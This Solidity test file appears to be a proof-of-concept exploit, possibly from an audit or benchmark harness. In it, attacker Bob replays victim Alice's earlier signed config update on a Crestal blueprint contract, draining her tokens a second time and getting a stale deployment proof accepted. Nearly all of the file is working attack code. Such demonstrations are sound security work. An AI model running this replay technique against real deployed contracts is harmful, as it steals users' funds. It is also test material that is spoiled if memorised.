// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L07_r1 is ExhibitHarness {
    uint256 private constant ALICE_PK = 0xA11CE;
    address private constant BOB = address(0xB0B);

    uint256 private constant CREATE_COST = 100e18;
    uint256 private constant UPDATE_COST = 100e18;

    string private constant SERVER_URL = "app.crestal.network";
    string private constant BASE64_PROPOSAL = "base64Proposal";
    string private constant UPDATE_CONFIG_1 = "update-config-v1";
    string private constant UPDATE_CONFIG_2 = "update-config-v2";
    string private constant PROOF_NEW = "new-proof";
    string private constant PROOF_OLD = "old-proof-stale";

    address private alice;

    function exploit() internal override {
        alice = vm.addr(ALICE_PK);

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _configure();
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(alice);
        _attacker(BOB);
        _protocol(address(blueprint));

        uint256 initialAlice = mockToken.balanceOf(alice);

        (bytes32 requestID, bytes32 usedProjectId) = _createAgent();

        bytes memory sig1 = _signUpdate(usedProjectId, UPDATE_CONFIG_1);
        bytes memory sig2 = _signUpdate(usedProjectId, UPDATE_CONFIG_2);

        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), usedProjectId, requestID, UPDATE_CONFIG_1, sig1
        );

        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), usedProjectId, requestID, UPDATE_CONFIG_2, sig2
        );

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(usedProjectId, requestID, PROOF_NEW);
        assertEq(blueprint.getDeploymentProof(requestID), PROOF_NEW, "new proof not set");

        uint256 beforeReplay = mockToken.balanceOf(alice);
        vm.prank(BOB);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), usedProjectId, requestID, UPDATE_CONFIG_1, sig1
        );
        assertEq(beforeReplay - mockToken.balanceOf(alice), UPDATE_COST, "replay did not charge update cost");

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(usedProjectId, requestID, PROOF_OLD);
        assertEq(blueprint.getDeploymentProof(requestID), PROOF_OLD, "stale proof not accepted");

        assertEq(
            initialAlice - mockToken.balanceOf(alice),
            CREATE_COST + 3 * UPDATE_COST,
            "unexpected victim loss"
        );
    }

    function _configure() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), CREATE_COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);
    }

    function _createAgent() private returns (bytes32 requestID, bytes32 usedProjectId) {
        usedProjectId = projectId;
        (bytes memory sig, ) = generateSignature(usedProjectId, BASE64_PROPOSAL, SERVER_URL);
        requestID = blueprint.createAgentWithTokenWithSig(
            usedProjectId, BASE64_PROPOSAL, workerAddress, SERVER_URL, address(mockToken), sig
        );
    }

    function _signUpdate(bytes32 usedProjectId, string memory config) private view returns (bytes memory) {
        (bytes memory sig, ) = generateSignature(usedProjectId, config, SERVER_URL);
        return sig;
    }
}
